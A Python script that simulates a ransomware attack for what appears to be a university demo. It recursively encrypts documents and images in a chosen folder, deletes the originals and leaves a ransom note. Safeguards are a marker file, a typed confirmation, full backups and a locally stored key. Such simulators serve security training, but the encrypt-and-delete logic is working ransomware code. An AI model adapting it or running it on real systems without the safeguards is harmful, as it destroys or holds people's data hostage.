import os
import sys
import time
from pathlib import Path
from typing import List
from cryptography.fernet import Fernet

ALLOWED_EXTS = {".txt", ".pdf", ".docx", ".xlsx", ".pptx", ".jpg", ".jpeg", ".png", ".csv", ".json"}
MAX_FILES = 200          # extra safety: don't process more than this
MAX_SIZE_BYTES = 15_000_000  # 15 MB per file safety cap
MARKER_TEXT = "I ALLOW THIS DEMO"
MARKER_FILE = "ALLOW_DEMO.txt"

RANSOM_NOTE = """\
====================== DEMO RANSOM NOTE ======================
This is a SAFE UNIVERSITY DEMO. No payment is required.

Your files in this demo folder were encrypted with a one-time key.
To recover them, run the provided decryptor using the key file:
  .demo_key.txt

If you are seeing this in a real incident:
 - Disconnect the affected device from the network
 - Inform the Incident Response Team immediately
 - Do NOT pay real ransoms
==============================================================
"""

def find_target_dir() -> Path:
    if len(sys.argv) < 2:
        print("Usage: python simulate_ransomware.py <TARGET_FOLDER>")
        sys.exit(1)
    p = Path(sys.argv[1]).expanduser().resolve()
    if not p.exists() or not p.is_dir():
        print(f"[!] Target folder not found: {p}")
        sys.exit(1)
    return p

def safety_checks(target: Path):
    marker = target / MARKER_FILE
    if not marker.exists():
        print(f"[!] Safety check failed: {MARKER_FILE} not found in {target}")
        sys.exit(1)
    if marker.read_text(encoding="utf-8", errors="ignore").strip() != MARKER_TEXT:
        print(f"[!] Safety check failed: {MARKER_FILE} does not contain the exact text: {MARKER_TEXT!r}")
        sys.exit(1)

def gather_files(target: Path) -> List[Path]:
    files = []
    for item in target.rglob("*"):
        if item.is_file():
            if item.suffix.lower() in ALLOWED_EXTS and not item.name.endswith(".locked"):
                # skip our own artifacts
                if item.name in {MARKER_FILE, ".demo_key.txt", "README_RECOVER_FILES.txt"}:
                    continue
                if ".demo_safe_backup" in str(item):
                    continue
                if item.stat().st_size <= MAX_SIZE_BYTES:
                    files.append(item)
    files.sort()
    return files[:MAX_FILES]

def create_note_and_key(target: Path) -> Path:
    note = target / "README_RECOVER_FILES.txt"
    note.write_text(RANSOM_NOTE, encoding="utf-8")

    key_file = target / ".demo_key.txt"
    if key_file.exists():
        # if rerun, keep existing key to allow decryption
        key = key_file.read_bytes()
    else:
        key = Fernet.generate_key()
        key_file.write_bytes(key)
    return key_file

def encrypt_files(files: List[Path], key: bytes, target: Path):
    f = Fernet(key)
    backup_root = target / ".demo_safe_backup"
    backup_root.mkdir(exist_ok=True)

    log_file = target / "incident_demo_log.jsonl"
    with log_file.open("a", encoding="utf-8") as log:
        for src in files:
            rel = src.relative_to(target)
            backup_path = backup_root / rel
            backup_path.parent.mkdir(parents=True, exist_ok=True)

            # Copy original to backup (so we never lose data)
            data = src.read_bytes()
            backup_path.write_bytes(data)

            # Encrypt original and replace with .locked alongside it
            ciphertext = f.encrypt(data)
            locked_path = src.with_suffix(src.suffix + ".locked")
            locked_path.write_bytes(ciphertext)

            # Optionally remove/overwrite the original to look realistic
            # (We remove to simulate impact, but it's safe since we backed it up)
            try:
                src.unlink()
            except Exception:
                pass

            event = {
                "ts": int(time.time()),
                "action": "encrypt",
                "file": str(src),
                "locked": str(locked_path),
                "backup": str(backup_path),
                "size": len(data)
            }
            # lightweight log line
            log.write(str(event) + "\n")
            print(f"[+] Encrypted: {src.name}  ->  {locked_path.name}")

def main():
    target = find_target_dir()
    print(f"[*] Target: {target}")

    safety_checks(target)
    print("[*] Safety checks passed.")

    files = gather_files(target)
    if not files:
        print("[!] No eligible files found to encrypt. Add some test files with allowed extensions and try again.")
        sys.exit(0)

    # Final explicit confirmation
    print("\nAbout to encrypt copies of up to", len(files), "files in this demo folder only.")
    print("Type EXACTLY: I UNDERSTAND THIS IS A DEMO")
    confirm = input("> ").strip()
    if confirm != "I UNDERSTAND THIS IS A DEMO":
        print("[!] Aborted by user.")
        sys.exit(1)

    key_file = create_note_and_key(target)
    key = key_file.read_bytes()
    print(f"[*] Key saved to: {key_file}")

    encrypt_files(files, key, target)
    print("\n[✓] Demo complete. A ransom note and .locked files are present.")
    print("    Backups are in .demo_safe_backup. Use decrypt_demo.py to restore.")

if __name__ == "__main__":
    main()
